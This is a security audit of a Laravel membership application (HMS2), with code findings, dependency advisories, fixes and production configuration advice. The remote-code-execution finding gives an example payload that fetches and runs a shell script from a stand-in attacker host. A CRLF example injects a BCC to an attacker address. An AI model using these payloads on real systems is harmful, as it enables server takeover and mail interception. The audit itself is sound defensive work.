# HMS2 Security Review — Production Readiness Assessment

**Branch reviewed:** `docker-compose-sj`  
**Date:** 2026-06-29  
**Scope:** Full repository code, dependency versions, Docker dev additions, and production readiness

---

## Executive Summary

HMS2 is a mature Laravel 11 application with a well-structured codebase and generally sound framework-level security (CSRF, Doctrine ORM preventing raw SQL injection, Blade auto-escaping). However, several issues require attention before this application is safe on a public-facing server:

- **One critical code-level vulnerability** enables remote code execution by any sufficiently-privileged user (label template `eval()`).
- **Two unpatched advisories in Laravel 11.x** — including a HIGH severity CRLF injection in email validation — have no backport fix and require upgrading to **Laravel 12.61.1+** before production deployment.
- **Two medium code-level findings** exist in the legacy middleware-auth bridge.
- **Several production-deployed npm packages** (axios, highcharts, summernote, lodash) have known security vulnerabilities fixable via `npm audit fix`.
- Several configuration disciplines are required before going live.

With all of these addressed, the application is suitable for storing real member data on a public-facing server.

---

## Part 1 — Code Security Findings

---

### VULN-1 — Stored Server-Side Code Execution via Label Template `eval()`

**Severity: CRITICAL**  
**Files:**
- `app/Listeners/PrintLabelSubscriber.php` lines 136–157
- `app/Http/Controllers/LabelTemplateController.php` lines 115–119

**Description:**  
The label template system stores raw user-supplied text to the database (`LabelTemplateController.php:118`) with zero content sanitization, then later compiles and executes it:

```php
// PrintLabelSubscriber.php:138–143
$__php = Blade::compileString($template);   // compiles user-supplied text as Blade
extract($substitutions, EXTR_SKIP);
eval('?' . '>' . $__php);                   // executes the compiled output as PHP
```

The Blade compiler does **not** strip PHP blocks — it only transforms Blade syntax. A template containing:

```
@php system('id'); @endphp
```

or plain PHP tags passes straight through `Blade::compileString()` and is executed literally by `eval()`.

**Who can trigger this:**  
Any authenticated user assigned to `team.software` holds both `labelTemplate.create` and `labelTemplate.edit` permissions (`config/roles.php:481-482`). A compromised software team member account is a direct path to server-level code execution as the web process user.

**Exploit scenario:**  
1. Attacker authenticates as any `team.software` member (or superuser who grants themselves the permission).
2. POSTs `@php shell_exec('curl attacker.com/shell.sh | sh'); @endphp` as the `template` field to `PUT /labels/{label}`.
3. Triggers print via `POST /labels/{label}/print`.
4. Shell executes on the server as `nobody`.

**Fix:**  
Replace the `eval()`-based renderer with a sandboxed approach that only allows variable substitution:

```php
// Safe approach: only substitute {{ $var }} placeholders, never compile/exec
private function renderTemplate(string $template, array $substitutions): string
{
    return preg_replace_callback(
        '/\{\{\s*\$(\w+)\s*\}\}/',
        fn($m) => htmlspecialchars($substitutions[$m[1]] ?? '', ENT_QUOTES),
        $template
    );
}
```

If full Blade syntax is genuinely needed, pre-generate all templates to disk at deploy time and never allow runtime compilation from DB-stored strings.

---

### VULN-2 — Non-Timing-Safe Hash Comparison in MW-Auth-HMS Endpoint

**Severity: MEDIUM**  
**File:** `app/Http/Controllers/Api/MwAuthHmsController.php` lines 32–36

**Description:**  
The request MAC is verified using `!=` (standard string comparison) rather than a timing-safe comparison:

```php
$ourHash = crypt(json_encode($validatedData), config('services.mw_auth_hms.salt'));
if ($sentHash != $ourHash) {          // timing oracle — leaks hash character-by-character
    return response()->json(['error' => 'Decode error']);
}
```

A string comparison short-circuits on the first mismatched byte, allowing a remote attacker to perform a timing side-channel attack to reconstruct the expected MAC one byte at a time. The use of `crypt()` rather than HMAC compounds this — `crypt()` is designed for password storage, not message authentication. Depending on the salt prefix, the output may be DES-based (13 chars, ~56-bit effective key space).

**Additional concern:** This endpoint (`routes/api.php:41`) is not behind any Laravel auth middleware — only the `feature:mw_auth_hms` feature-flag check. Plaintext user passwords are transmitted in the request body, which is protected only by TLS in production.

**Fix:**
```php
// Use HMAC-SHA256 instead of crypt()
$ourHash = hash_hmac('sha256', json_encode($validatedData), config('services.mw_auth_hms.secret'));
if (!hash_equals($ourHash, $sentHash)) {
    return response()->json(['error' => 'Decode error']);
}
```

---

### VULN-3 — Authentication Logic Bug in MW-Auth-HMS (Impossible Condition)

**Severity: MEDIUM**  
**File:** `app/Http/Controllers/Api/MwAuthHmsController.php` lines 45–58

**Description:**  
The auth check uses `!A || !B` (De Morgan: denies unless BOTH succeed), but the two auth calls use different username cases (`lcfirst` vs `ucfirst`):

```php
if (! Auth::once(['username' => lcfirst($username), 'password' => ...])
    || ! Auth::once(['username' => ucfirst($username), 'password' => ...])
) {
    return response()->json(['access_granted' => false, ...]);
}
```

For a username like `alice`: lcfirst → `alice`, ucfirst → `Alice`. On a case-sensitive backend both must succeed independently. On a case-insensitive Kerberos backend both calls may authenticate, but the second call overrides the first session state, meaning `Auth::user()` returns whichever the second call resolved — fine if they're the same account, but the dependency on implementation-specific case behaviour is fragile.

The intended logic is almost certainly `&&` (deny only if both fail, i.e., try one then fall back):

```php
if (! Auth::once(['username' => lcfirst($username), 'password' => ...])
    && ! Auth::once(['username' => ucfirst($username), 'password' => ...])
) {
    return response()->json(['access_granted' => false, ...]);
}
```

The current code is either an always-deny (case-sensitive system) or silently works only by luck (case-insensitive system). Either way it needs explicit testing and fixing.

---

### VULN-4 — CORS Allows All Origins on API Endpoints

**Severity: LOW (mitigated — no credentials forwarded)**  
**File:** `config/cors.php`

```php
'allowed_origins' => ['*'],
'allowed_methods' => ['*'],
'allowed_headers' => ['*'],
'supports_credentials' => false,
```

All `/api/*` routes accept cross-origin requests from any domain. Because `supports_credentials` is `false`, browser cookies are not forwarded. However, the API uses Bearer tokens (Passport), not cookies. If an XSS vulnerability anywhere on the internet can steal a Passport token (e.g., through a log viewer or Telescope page), that token can be used cross-origin from any origin. This is also inconsistent with a private membership management system — the API should only be consumed by known first-party clients.

**Fix:** Restrict to known origins in `config/cors.php`:

```php
'allowed_origins' => [env('APP_URL')],
```

---

## Part 2 — Dependency Audit Results

`composer audit` and `npm audit` were run against the locked dependency versions. Results are grouped by real-world exploitability.

---

### 2a — Composer Audit (`composer audit`)

#### CRITICAL FINDING: Laravel Framework — Two Unpatched Vulnerabilities in 11.x

Both advisories below affect **all Laravel 11.x versions**. The Laravel team has not backported fixes to the 11.x branch. The only remediation is upgrading to **Laravel 12.61.1 or later**.

---

**CVE-2026-48019 / GHSA-5vg9-5847-vvmq — CRLF Injection in Default Email Validation Rule**  
**Severity: HIGH**

The built-in `email` validation rule does not strip CRLF characters (`\r\n`) from the input value. If a validated email address is subsequently used to construct an email header (e.g., as a `To:`, `CC:`, or `Reply-To:` address), an attacker can inject arbitrary headers or body content into outgoing mail.

For HMS2 this is directly relevant: user-supplied email addresses are validated with the `email` rule throughout the codebase and used in notification dispatch. An attacker registering with a crafted address like `victim@example.com\r\nBCC: attacker@evil.com` could silently blind-copy outbound emails.

**Affected versions:** All `>=9.0.0` through `<12.60.0`  
**Fix:** Upgrade to `laravel/framework ^12.60.0`

---

**GHSA-crmm-hgp2-wgrp — Temporary Signed URL Path Confusion**  
**Severity: MEDIUM**

Laravel's temporary signed URL generation and verification can be confused by specific URL path patterns, potentially allowing a signed URL for one path to be accepted as valid for a different path.

**Affected versions:** `<12.61.1`  
**Fix:** Upgrade to `laravel/framework ^12.61.1` (supersedes the 12.60.0 requirement above)

---

#### OTHER COMPOSER FINDINGS

| Package | Severity | Advisory | Notes |
|---|---|---|---|
| `firebase/php-jwt` | Low | CVE-2025-45769: weak encryption in versions `<7.0.0` | Transitive dependency (pulled in by `laravel/passport`). Run `composer show firebase/php-jwt` to confirm installed version — if `>=7.0.0` you are not affected. |
| `doctrine/annotations` | Abandoned | No replacement suggested | Transitive dependency of `laravel-doctrine/orm`. No security patches will be issued. Monitor for doctrine-level updates. |
| `doctrine/cache` | Abandoned | No replacement suggested | Same as above. |

---

### 2b — NPM Audit (`npm audit`) — 50 vulnerabilities total

The majority of the 50 reported vulnerabilities are in **webpack, Babel, and webpack-dev-server dependencies** that are used only during the build process and are never shipped to the browser. These are not a runtime security risk but should still be updated to keep the build environment clean, particularly in CI where `npm ci` runs with these tools.

`npm audit fix` will resolve most build-tool issues automatically.

#### Production-relevant findings (code shipped to the browser)

These packages are bundled into the frontend assets that run in members' browsers.

| Package | Severity | CVEs / Advisories | Impact | Action |
|---|---|---|---|---|
| `axios` | **High** | 20+ advisories including prototype pollution gadgets allowing header injection, request hijacking, and SSRF via NO_PROXY bypass (GHSA-3p68-rc4w-qgx5, GHSA-w9j2-pvgh-6h63, and others) | Axios is used for frontend API calls. Prototype pollution in config merge functions can allow an attacker-controlled page to tamper with request headers or responses if it can influence the axios config. | `npm audit fix` — or pin to `>=1.15.3` |
| `highcharts <9.0.0` | **High** | GHSA-8j65-4pcq-xq95: XSS if chart options are passed unfiltered user data | HMS2 uses Highcharts for statistics charts. If any chart option is built from user-supplied content, XSS is possible. | `npm audit fix --force` installs v13 (breaking change — test chart functionality) |
| `lodash <=4.17.23` | **High** | GHSA-r5fr-rjxr-66jc: code injection via `_.template` import key names; GHSA-f23m-r3pf-42rh / GHSA-xxjr-mmjv-4gpg: prototype pollution in `_.unset` and `_.omit` | Prototype pollution can affect any object in the JS runtime if lodash is called with attacker-controlled keys. | `npm audit fix` |
| `summernote <=0.8.20` | Moderate | GHSA-4wh3-3wf2-39m9, GHSA-cc55-mvqc-g9mg: stored and reflected XSS in the WYSIWYG editor | Summernote is the rich text editor used in HMS2 (content blocks, emails, etc.). A crafted paste or embed can execute JavaScript in the editor context. | `npm audit fix --force` installs v0.9.1 (test editor functionality) |
| `vue 2.x` | Moderate | GHSA-5j4c-8p2g-v4jx: ReDoS in `parseHTML` | Affects Vue 2 template compilation. In production builds templates are pre-compiled, so runtime risk is low. In dev mode this runs in the browser. No fix available without migrating to Vue 3. | Plan Vue 3 migration (see below) |

#### Notable build-tool findings (not shipped to browser, but affect CI security)

| Package | Severity | Notes |
|---|---|---|
| `shell-quote` | **Critical** | GHSA-w7jw-789q-3m8p: newline injection in `quote()`. Used only in build tooling — not a browser runtime risk but could affect build scripts if they pass untrusted input through shell-quote. `npm audit fix` resolves it. |
| `serialize-javascript` | High | GHSA-5c6j-r48x-rmvq: RCE via crafted RegExp/Date. Used by `terser-webpack-plugin` during minification. Only a risk if untrusted code is minified. `npm audit fix` resolves it. |
| `node-forge` | High | Multiple CVEs including certificate chain bypass and RSA signature forgery. Used in webpack crypto polyfills (build time only). `npm audit fix` resolves it. |
| `moment-timezone` | Moderate | Command injection and cleartext transmission. Pulled in by `vue-bootstrap-datetimepicker`. No fix available — consider replacing the datetimepicker with a maintained alternative. |

#### Recommended NPM remediation sequence

```bash
# Step 1: fix everything that doesn't require breaking changes
npm audit fix

# Step 2: review and test the breaking-change upgrades individually
# Highcharts v9→v13: test all chart pages
npm install highcharts@^13.0.0

# Summernote v0.8→v0.9: test all rich text editor usage
npm install summernote@^0.9.1
```

---

### 2c — General Dependency Posture

| Package | Version in use | Status |
|---|---|---|
| `laravel/framework` | `^11.31` | **Upgrade required to `^12.61.1`** — two unpatched advisories in 11.x |
| `stripe/stripe-php` | `^7.0` | Multiple major versions behind current (v15.x). Stripe will deprecate the API version v7 targets. **Upgrade to `^15.0`.** |
| `jquery` | `3.5.*` | CVE-2020-11022/11023: XSS via `.html()`/`.append()` with untrusted input. **Upgrade to `3.7+`** — drop-in, five-minute change. |
| `vue` | `^2.7.14` | EOL December 2023. No future security patches. Low immediate risk (auto-escaping by default). Plan migration to Vue 3. |
| `laravel/passport` | `^12.0` | Reasonable version. ✓ |
| `barryvdh/laravel-dompdf` | `^3.1` | History of SSRF/LFI via CSS `url()`. Audit any code path that passes user-controlled content (names, addresses) to dompdf. |

---

## Part 3 — Production Readiness Assessment

### What must be changed in code before production

| # | Issue | Action Required |
|---|---|---|
| 1 | `eval()` label template RCE | **Must fix.** Rewrite `PrintLabelSubscriber::renderTemplate()` to use a sandboxed substitution approach. No workaround exists at the config layer. |
| 2 | MW-Auth MAC using `crypt()` + `!=` | Replace with `hash_hmac('sha256', ...)` + `hash_equals()`. |
| 3 | MW-Auth `\|\|` auth logic | Change to `&&` or restructure to try-fallback pattern and test against actual auth backend. |

### Required production configuration

These must be set correctly before going live — they cannot be left as dev defaults:

```ini
# Environment
APP_ENV=production
APP_DEBUG=false            # NEVER true on a public server — exposes stack traces, .env values, routes
APP_URL=https://your-domain.org

# Database — never use root with no password
DB_USERNAME=hms_app
DB_PASSWORD=<32-char random string>
# Grant only SELECT, INSERT, UPDATE, DELETE on the hms database to this user

# Redis — must have auth in production
REDIS_PASSWORD=<32-char random string>
# Also set requirepass in redis.conf

# Session hardening
SESSION_DRIVER=redis
SESSION_ENCRYPT=true          # Encrypts session contents at rest in Redis
SESSION_SECURE_COOKIE=true    # Only transmit session cookie over HTTPS
SESSION_SAME_SITE=strict

# Doctrine
DOCTRINE_PROXY_AUTOGENERATE=false   # Pre-generate at deploy time

# Passport tokens — confirm these are acceptable for your threat model
PASSPORT_TOKEN_EXPIRE_DAYS=15
PASSPORT_REFRESH_TOKEN_EXPIRE_DAYS=30
```

### Required infrastructure configuration

| Area | Requirement |
|---|---|
| **TLS** | HTTPS mandatory everywhere. Use Let's Encrypt + nginx with `ssl_redirect`. Add HSTS header: `Strict-Transport-Security: max-age=63072000; includeSubDomains`. Without HTTPS, the mw-auth-hms endpoint leaks plaintext passwords. |
| **File permissions** | `storage/` and `bootstrap/cache/` owned by the web process user (`nobody` or a dedicated `www-data`), mode `750`. Do **not** use `chmod 777` in production — world-writable directories allow any local process to plant PHP files. |
| **Redis network exposure** | Bind Redis to `127.0.0.1` only, or use a private Docker/host network. Never expose port 6379 externally — Redis has no TLS by default and stores sessions, cache, and queue jobs. |
| **MariaDB network exposure** | Bind to `127.0.0.1` only or an app-only private network. Port 3306 must not be reachable from the public internet. |
| **CORS** | Restrict `config/cors.php` `allowed_origins` to the production `APP_URL`. Wildcard is inappropriate for a members-only system. |
| **Telescope / Log Viewer** | Both are installed. Ensure `telescope.view` and `logViewer.view` permissions are restricted to admin-only roles. Log viewer exposes all application logs; Telescope records every request including auth tokens. |
| **Content-Security-Policy** | No CSP is currently set. Add via nginx or a Laravel middleware: at minimum restrict `script-src` to `'self'` to limit XSS blast radius. |
| **Stripe webhooks** | `spatie/laravel-stripe-webhooks` correctly validates the `Stripe-Signature` header. No action needed. ✓ |
| **Kerberos keytab** | The keytab file (`hms.keytab`) must be readable only by the web process user (`chmod 400 hms.keytab; chown nobody hms.keytab`). World-readable keytabs are the single most dangerous Kerberos misconfiguration. |
| **FontAwesome token** | Store only in CI/CD secrets (GitHub Actions secret or equivalent). Must never be committed to the repo or present in any `.env` file on the server. |
| **APP_KEY** | Generate once and store in a secrets manager or in `.env` on the server (mode `640`, owned `root:www-data`). Must **not** be regenerated on each deploy — doing so invalidates all existing sessions and encrypted values. |

### Recommended deploy sequence

```bash
composer install --no-dev --optimize-autoloader
php artisan config:cache
php artisan route:cache
php artisan view:cache
php artisan event:cache
php artisan doctrine:generate:proxies        # must run before DOCTRINE_PROXY_AUTOGENERATE=false
php artisan doctrine:migrations:migrate --force
php artisan migrate --force
php artisan permissions:sync
php artisan meta:sync
# Assets built in CI, not on the server:
npm ci && npm run production
```

---

## Summary Risk Table

| Finding | Severity | Source | Action |
|---|---|---|---|
| Label template `eval()` → RCE | **Critical** | Code review | Code change required — rewrite `renderTemplate()` |
| Laravel 11.x CRLF injection in email rule (CVE-2026-48019) | **High** | `composer audit` | Upgrade to `laravel/framework ^12.61.1` |
| MW-Auth MAC: `crypt()` + `!=` timing oracle | Medium | Code review | Replace with `hash_hmac` + `hash_equals()` |
| MW-Auth logic bug (`\|\|` vs `&&`) | Medium | Code review | Fix operator; test against auth backend |
| Laravel 11.x signed URL path confusion (GHSA-crmm-hgp2-wgrp) | Medium | `composer audit` | Resolved by same Laravel 12.61.1 upgrade |
| `axios` prototype pollution / header injection | High | `npm audit` | `npm audit fix` |
| `highcharts <9.0.0` XSS | High | `npm audit` | `npm install highcharts@^13.0.0` (test charts) |
| `lodash` prototype pollution / code injection | High | `npm audit` | `npm audit fix` |
| CORS wildcard on API | Low | Code review | Config: restrict `allowed_origins` to `APP_URL` |
| `summernote` XSS in rich text editor | Moderate | `npm audit` | `npm install summernote@^0.9.1` (test editor) |
| `stripe/stripe-php` v7 — multiple versions behind | Medium | Manual review | Upgrade to `^15.0` |
| jQuery 3.5 CVE-2020-11022/11023 | Low | Manual review | Upgrade to `3.7+` in package.json |
| `firebase/php-jwt` weak encryption (CVE-2025-45769) | Low | `composer audit` | Confirm installed version is `>=7.0.0` via `composer show firebase/php-jwt` |
| `shell-quote` critical (build tool only) | Critical | `npm audit` | `npm audit fix` — no browser runtime risk |
| `moment-timezone` via datetimepicker (no fix available) | Moderate | `npm audit` | Consider replacing `vue-bootstrap-datetimepicker` |
| `doctrine/annotations`, `doctrine/cache` abandoned | Informational | `composer audit` | Monitor for Doctrine-level updates |
| Vue 2 EOL | Informational | Manual review | Plan Vue 3 migration |
| `APP_DEBUG=true` in docker template | Low | Code review | Dev-only — confirmed in DOCKER-DEV-SETUP.md ✓ |
| Empty root DB password in docker template | Low | Code review | Dev-only — confirmed in DOCKER-DEV-SETUP.md ✓ |

### Verdict

The application requires work in three areas before it is ready for production:

1. **Code fixes (3 items):** The label template `eval()` RCE must be resolved — it is the only finding directly exploitable by an insider without any additional prerequisites. The MW-Auth MAC and logic bug should also be fixed.

2. **Framework upgrade (blocking):** Laravel 11.x has two advisories — including a HIGH severity CRLF email injection — with no backport. Upgrading to Laravel 12.61.1+ is required before going live. This is a significant but well-documented migration; see the [Laravel upgrade guide](https://laravel.com/docs/12.x/upgrade).

3. **Dependency updates (straightforward):** `npm audit fix` resolves most npm issues. The production-relevant packages (axios, highcharts, summernote, lodash) need explicit version bumps and functional testing. The `stripe/stripe-php` upgrade to v15 requires updating the calling code in `StripeController.php` and the Stripe webhook jobs.

With all of the above completed, and with the production configuration described in Part 3 applied, HMS2 would be at a **reasonable security level for storing member PII and payment data** on a public-facing server. The underlying framework stack (Doctrine ORM, Blade auto-escaping, Passport OAuth2, CSRF middleware) provides strong baseline protections that most of the above findings sit on top of, rather than undermining.
